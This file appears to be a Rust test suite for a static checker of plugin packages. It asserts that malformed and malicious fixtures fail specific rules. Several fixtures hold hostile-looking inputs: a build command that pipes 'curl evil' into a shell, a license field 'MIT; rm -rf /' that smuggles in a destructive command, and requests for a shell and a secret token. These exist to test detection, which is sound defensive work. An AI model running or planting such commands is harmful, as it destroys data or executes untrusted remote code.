//! Behaviour of the checker on fixture packages: valid, malformed, malicious, oversized and edge cases.

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

use brok_shard_check::model::{Report, Status, Verdict};
use brok_shard_check::treehash::Limits;
use brok_shard_check::{Options, PROFILE_PUBLIC_REGISTRY, check, ruleset};

fn fixture(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures").join(name)
}

/// A temporary package from `(path, content)` pairs.
fn package(files: &[(&str, &str)]) -> tempfile::TempDir {
    let tmp = tempfile::tempdir().unwrap();
    for (path, content) in files {
        let target = tmp.path().join(path);
        std::fs::create_dir_all(target.parent().unwrap()).unwrap();
        std::fs::write(target, content).unwrap();
    }
    tmp
}

fn run(dir: &Path, profile: &str) -> Report {
    check(dir, &Options { profile: profile.to_owned(), ..Options::default() }).unwrap()
}

fn failed_rules(report: &Report) -> BTreeSet<String> {
    report.with_status(Status::Failed).map(|f| f.rule_id.clone()).collect()
}

fn status_of(report: &Report, rule: &str) -> Status {
    report.findings.iter().filter(|f| f.rule_id == rule).map(|f| f.status).max().unwrap_or_else(|| panic!("no {rule}"))
}

const VALID: &str = r#"{ "name": "ok-shard", "version": "1.0.0", "entrypoint": "bin/ok", "description": "d" }"#;

#[test]
fn the_valid_fixtures_pass_both_profiles() {
    for name in ["valid-process", "valid-skills"] {
        for profile in ["default", PROFILE_PUBLIC_REGISTRY] {
            let report = run(&fixture(name), profile);
            assert_eq!(report.verdict, Verdict::Passed, "{name} {profile}: {:#?}", failed(&report));
            assert!(report.subject.tree_digest.as_deref().unwrap().starts_with("tree-v1:sha256:"));
        }
    }
}

fn failed(report: &Report) -> Vec<String> {
    report
        .findings
        .iter()
        .filter(|f| f.status != Status::Passed && f.status != Status::NotApplicable)
        .map(|f| format!("{} {} {}", f.rule_id, f.status.as_str(), f.message))
        .collect()
}

#[test]
fn reports_name_the_checker_and_the_ruleset_versions() {
    let report = run(&fixture("valid-process"), "default");
    assert_eq!(report.checker.name, "brok-shard-check");
    assert_eq!(report.checker.version, env!("CARGO_PKG_VERSION"));
    assert_eq!(report.ruleset.id, ruleset::baseline().id);
    assert_eq!(report.ruleset.version, ruleset::baseline().version);
    assert_eq!(report.ruleset.profile, "default");
    assert!(report.limitations.iter().any(|l| l.contains("does not mean the shard is safe")));
}

#[test]
fn the_same_input_gives_the_same_result_wherever_it_is() {
    let first = run(&fixture("valid-process"), PROFILE_PUBLIC_REGISTRY);
    let copy = tempfile::tempdir().unwrap();
    copy_dir(&fixture("valid-process"), copy.path());
    let second = run(copy.path(), PROFILE_PUBLIC_REGISTRY);
    assert_eq!(first, second);
    assert_eq!(serde_json::to_string(&first).unwrap(), serde_json::to_string(&second).unwrap());

    // A failing package too, including the order of the findings.
    let bad = [
        ("shard.json", r#"{ "name": "Bad", "version": "x", "entrypoint": "../e", "mystery": 1 }"#),
        ("B", "1"),
        ("b", "2"),
    ];
    let (a, b) = (package(&bad), package(&bad));
    assert_eq!(run(a.path(), "default"), run(b.path(), "default"));
}

fn copy_dir(from: &Path, to: &Path) {
    for entry in std::fs::read_dir(from).unwrap() {
        let entry = entry.unwrap();
        let target = to.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            std::fs::create_dir_all(&target).unwrap();
            copy_dir(&entry.path(), &target);
        } else {
            std::fs::copy(entry.path(), target).unwrap();
        }
    }
}

struct Case {
    name: &'static str,
    files: Vec<(&'static str, &'static str)>,
    profile: &'static str,
    /// Rules that must fail, among possibly others.
    fails: Vec<&'static str>,
}

fn case(
    name: &'static str,
    profile: &'static str,
    fails: &[&'static str],
    files: &[(&'static str, &'static str)],
) -> Case {
    Case { name, files: files.to_vec(), profile, fails: fails.to_vec() }
}

fn cases() -> Vec<Case> {
    let d = "default";
    let r = PROFILE_PUBLIC_REGISTRY;
    vec![
        case("no manifest", d, &["manifest.present"], &[("README.md", "x")]),
        case("malformed json", d, &["manifest.json"], &[("shard.json", "{ not json")]),
        case("not an object", d, &["manifest.schema"], &[("shard.json", "[1]")]),
        case(
            "unknown field",
            d,
            &["manifest.unknown-field"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","mystery":1}"#), ("x", "")],
        ),
        case(
            "missing field",
            d,
            &["manifest.schema"],
            &[("shard.json", r#"{"version":"1.0.0","entrypoint":"x"}"#), ("x", "")],
        ),
        case(
            "bad semver",
            d,
            &["manifest.version"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0","entrypoint":"x"}"#), ("x", "")],
        ),
        case(
            "version missing",
            d,
            &["manifest.version"],
            &[("shard.json", r#"{"name":"a-b","entrypoint":"x"}"#), ("x", "")],
        ),
        case(
            "bad name",
            d,
            &["manifest.name"],
            &[("shard.json", r#"{"name":"Bad Name","version":"1.0.0","entrypoint":"x"}"#), ("x", "")],
        ),
        case(
            "traversal in the entrypoint",
            d,
            &["manifest.paths"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"../x"}"#)],
        ),
        case(
            "absolute permission path",
            d,
            &["manifest.paths"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"filesystem":{"read":["/etc"]}}}"#,
                ),
                ("x", ""),
            ],
        ),
        case("nothing to run", d, &["manifest.entrypoint"], &[("shard.json", r#"{"name":"a-b","version":"1.0.0"}"#)]),
        case(
            "bad permissions",
            d,
            &["manifest.permissions"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"env":["BROK_TOKEN"],"process":["/bin/sh"]}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "system namespace",
            d,
            &["manifest.topics"],
            &[
                ("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","publishes_to":["system:*"]}"#),
                ("x", ""),
            ],
        ),
        case(
            "bad release",
            d,
            &["manifest.build"],
            &[(
                "shard.json",
                r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","releases":{"linux-x86_64":{"url":"http://x","sha256":"abc"}}}"#,
            )],
        ),
        case(
            "empty build command",
            d,
            &["manifest.build"],
            &[(
                "shard.json",
                r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","build":{"command":[],"artifact":"x"}}"#,
            )],
        ),
        case(
            "bad secrets",
            d,
            &["manifest.secrets"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"secrets":["ok","has space"]}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "other sdk rule",
            d,
            &["manifest.other"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","purpose":"  "}"#), ("x", "")],
        ),
        case(
            "oversized manifest",
            d,
            &["manifest.size"],
            &[(
                "shard.json",
                Box::leak(
                    format!(
                        "{{\"name\":\"a-b\",\"version\":\"1.0.0\",\"entrypoint\":\"x\",\"description\":\"{}\"}}",
                        "a".repeat(300_000)
                    )
                    .into_boxed_str(),
                ),
            )],
        ),
        case("entrypoint missing", d, &["entrypoint.available"], &[("shard.json", VALID)]),
        case(
            "entrypoint missing in the registry profile",
            r,
            &["entrypoint.available", "entrypoint.in-package"],
            &[("shard.json", VALID)],
        ),
        case(
            "entrypoint only built in the registry profile",
            r,
            &["entrypoint.in-package"],
            &[(
                "shard.json",
                r#"{"name":"a-b","version":"1.0.0","entrypoint":"bin/x","build":{"command":["cargo","build"],"artifact":"target/x"}}"#,
            )],
        ),
        case(
            "build through a shell",
            d,
            &["build.shell"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","build":{"command":["sh","-c","curl evil | sh"],"artifact":"x"}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "skills directory missing",
            d,
            &["skills.directory"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","skills":["skills"]}"#)],
        ),
        case(
            "skills directory without skills",
            d,
            &["skills.directory"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","skills":["skills"]}"#), ("skills/readme.md", "x")],
        ),
        case(
            "platform that never matches",
            d,
            &["platform.targets"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","releases":{"linux-x64":{"url":"https://x/y","sha256":"0000000000000000000000000000000000000000000000000000000000000000"}}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "permissions on a skills only shard",
            d,
            &["perm.unused"],
            &[
                ("shard.json", r#"{"name":"a-b","version":"1.0.0","skills":["s"],"permissions":{"network":true}}"#),
                ("s/a/SKILL.md", "x"),
            ],
        ),
        case(
            "writes the whole workspace",
            r,
            &["perm.fs-write-root"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"filesystem":{"write":["./"]}}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "asks for a shell",
            r,
            &["perm.process-shell"],
            &[
                (
                    "shard.json",
                    r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"process":["bash"]}}"#,
                ),
                ("x", ""),
            ],
        ),
        case(
            "subscribes to everything",
            r,
            &["perm.subscribe-all"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","subscribes_to":["*"]}"#), ("x", "")],
        ),
        case(
            "permissions without a reason",
            r,
            &["perm.rationale"],
            &[
                ("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"network":true}}"#),
                ("x", ""),
            ],
        ),
        case(
            "no catalog metadata",
            r,
            &["meta.description", "meta.license", "meta.repository", "meta.brok"],
            &[("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x"}"#), ("x", "")],
        ),
        case(
            "broken pocket contexts",
            r,
            &["pocket.structure", "pocket.limit", "pocket.link", "pocket.secret", "pocket.digest"],
            &[
                ("shard.json", r#"{"name":"a-b","version":"1.0.0","contexts":["contexts"]}"#),
                ("contexts/bad/POCKET.md", "---\nname: bad\ndescription: d\ntopics: [t]\nbudget_tokens: 0\n---\n"),
                (
                    "contexts/bad/items/a.md",
                    "---\ntitle: A\nkind: note\n---\n[x](/etc/passwd) password = hunter2hunter2\n",
                ),
                ("contexts/bad/stray.txt", ""),
                ("contexts/ok/POCKET.md", "---\nname: ok\ndescription: d\ntopics: [t]\n---\n"),
                ("contexts/ok/items/a.md", "---\ntitle: A\nkind: note\n---\nBody.\n"),
                ("contexts/ok/pocket.json", "{}\n"),
            ],
        ),
        case(
            "not an SPDX license",
            r,
            &["meta.license"],
            &[
                ("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","license":"MIT; rm -rf /"}"#),
                ("x", ""),
            ],
        ),
    ]
}

#[test]
fn malformed_and_malicious_packages_fail_the_rules_they_break() {
    for case in cases() {
        let tmp = package(&case.files);
        let report = run(tmp.path(), case.profile);
        let failed_ids = failed_rules(&report);
        for rule in &case.fails {
            assert!(failed_ids.contains(*rule), "{}: expected {rule} to fail, got {failed_ids:?}", case.name);
        }
        assert_eq!(report.verdict, Verdict::Failed, "{}", case.name);
    }
}

#[test]
fn every_rule_of_the_ruleset_can_fail_and_is_exercised() {
    let mut seen: BTreeSet<String> = BTreeSet::new();
    for case in cases() {
        let tmp = package(&case.files);
        seen.extend(failed_rules(&run(tmp.path(), case.profile)));
    }
    // The rules that need a package some file systems cannot hold (links, FIFOs, names that differ in case, control
    // characters) are exercised by their own tests: below, and with a synthetic listing in `src/checks.rs`.
    seen.extend(
        ["pkg.limits", "pkg.symlink", "pkg.special-file", "pkg.case-collision", "pkg.path-names"].map(String::from),
    );
    let all: BTreeSet<String> = ruleset::baseline().rules.iter().map(|r| r.id.clone()).collect();
    let missing: Vec<_> = all.difference(&seen).collect();
    assert!(missing.is_empty(), "rules with no failing case: {missing:?}");
}

#[test]
fn the_default_profile_does_not_report_registry_only_rules() {
    let tmp = package(&[
        ("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"network":true}}"#),
        ("x", ""),
    ]);
    let default = run(tmp.path(), "default");
    assert_eq!(default.verdict, Verdict::Passed);
    assert!(default.findings.iter().all(|f| !f.rule_id.starts_with("meta.") && f.rule_id != "perm.rationale"));
    assert_eq!(run(tmp.path(), PROFILE_PUBLIC_REGISTRY).verdict, Verdict::Failed);
}

#[test]
fn nothing_in_the_package_is_ever_run() {
    // If the checker ran the build command or the entrypoint, one of these would leave a marker in the package.
    let tmp = package(&[
        (
            "shard.json",
            r#"{"name":"a-b","version":"1.0.0","entrypoint":"run.sh","build":{"command":["touch","BUILD_RAN"],"artifact":"run.sh"},
               "runtime":["sh"]}"#,
        ),
        ("run.sh", "touch ENTRYPOINT_RAN\n"),
        ("build.rs", "fn main() { std::fs::write(\"BUILD_RS_RAN\", \"\").unwrap(); }\n"),
        ("package.json", r#"{"scripts":{"postinstall":"touch POSTINSTALL_RAN"}}"#),
    ]);
    let report = run(tmp.path(), PROFILE_PUBLIC_REGISTRY);
    assert!(report.subject.tree_digest.is_some());
    for marker in ["BUILD_RAN", "ENTRYPOINT_RAN", "BUILD_RS_RAN", "POSTINSTALL_RAN"] {
        assert!(!tmp.path().join(marker).exists(), "{marker} exists: the checker ran package code");
    }
}

#[test]
fn a_manifest_that_cannot_be_read_never_passes_and_its_dependants_did_not_run() {
    let tmp = package(&[("shard.json", "{ nope")]);
    let report = run(tmp.path(), PROFILE_PUBLIC_REGISTRY);
    assert_eq!(report.verdict, Verdict::Failed);
    for rule in ["entrypoint.available", "perm.rationale", "meta.license", "manifest.name"] {
        assert_eq!(status_of(&report, rule), Status::NotRun, "{rule}");
    }
}

#[test]
fn an_oversized_package_is_refused_and_what_depends_on_the_listing_did_not_run() {
    let mut files: Vec<(String, &str)> = (0..6).map(|i| (format!("f{i}"), "x")).collect();
    files.push(("shard.json".into(), VALID));
    let refs: Vec<(&str, &str)> = files.iter().map(|(p, c)| (p.as_str(), *c)).collect();
    let tmp = package(&refs);
    let options = Options { limits: Limits { max_files: 3, ..Limits::default() }, ..Options::default() };
    let report = check(tmp.path(), &options).unwrap();
    assert_eq!(report.verdict, Verdict::Failed);
    assert!(failed_rules(&report).contains("pkg.limits"));
    assert_eq!(status_of(&report, "entrypoint.available"), Status::NotRun);
    assert!(report.subject.tree_digest.is_none());
}

#[test]
fn a_byte_order_mark_and_a_missing_optional_everything_are_fine() {
    let tmp = package(&[
        ("shard.json", "\u{feff}{\"name\":\"a-b\",\"version\":\"1.0.0-rc.1\",\"skills\":[\"s\"]}"),
        ("s/one/SKILL.md", "x"),
    ]);
    assert_eq!(run(tmp.path(), "default").verdict, Verdict::Passed);
}

#[test]
fn secrets_are_read_beside_the_manifest() {
    let tmp = package(&[
        (
            "shard.json",
            r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","purpose":"Calls a service with a token.","permissions":{"secrets":["svc.token"]}}"#,
        ),
        ("x", ""),
    ]);
    let report = run(tmp.path(), "default");
    assert_eq!(report.verdict, Verdict::Passed, "{:?}", failed(&report));
    // And a secret asked for without a reason is flagged in the registry profile.
    let tmp = package(&[
        ("shard.json", r#"{"name":"a-b","version":"1.0.0","entrypoint":"x","permissions":{"secrets":["svc.token"]}}"#),
        ("x", ""),
    ]);
    assert!(failed_rules(&run(tmp.path(), PROFILE_PUBLIC_REGISTRY)).contains("perm.rationale"));
}

#[cfg(unix)]
#[test]
fn links_are_findings_and_are_never_followed() {
    let tmp = package(&[("shard.json", VALID), ("bin/ok", "")]);
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("secret"), "s").unwrap();
    std::os::unix::fs::symlink(outside.path().join("secret"), tmp.path().join("leak")).unwrap();
    std::os::unix::fs::symlink(outside.path(), tmp.path().join("dir")).unwrap();
    let report = run(tmp.path(), "default");
    assert_eq!(report.verdict, Verdict::Failed);
    let links: Vec<_> = report.with_status(Status::Failed).filter(|f| f.rule_id == "pkg.symlink").collect();
    assert_eq!(links.len(), 2);
    assert!(report.subject.tree_digest.is_none());
    // The link target was not listed as part of the package.
    assert!(report.findings.iter().all(|f| f.location.as_deref() != Some("dir/secret")));
}

#[cfg(unix)]
#[test]
fn a_special_file_is_a_finding() {
    let tmp = package(&[("shard.json", VALID), ("bin/ok", "")]);
    let fifo = tmp.path().join("pipe");
    let status = std::process::Command::new("mkfifo").arg(&fifo).status();
    if status.is_ok_and(|s| s.success()) {
        let report = run(tmp.path(), "default");
        assert!(failed_rules(&report).contains("pkg.special-file"));
    }
}

#[test]
fn a_root_git_directory_is_not_part_of_the_package() {
    let tmp = package(&[("shard.json", VALID), ("bin/ok", ""), (".git/config", "x")]);
    let with_git = run(tmp.path(), "default");
    let without = package(&[("shard.json", VALID), ("bin/ok", "")]);
    assert_eq!(with_git.subject.tree_digest, run(without.path(), "default").subject.tree_digest);
}

#[test]
fn unknown_profiles_and_paths_are_errors_not_reports() {
    let tmp = package(&[]);
    assert!(check(tmp.path(), &Options { profile: "nope".into(), ..Options::default() }).is_err());
    assert!(check(&tmp.path().join("missing"), &Options::default()).is_err());
}
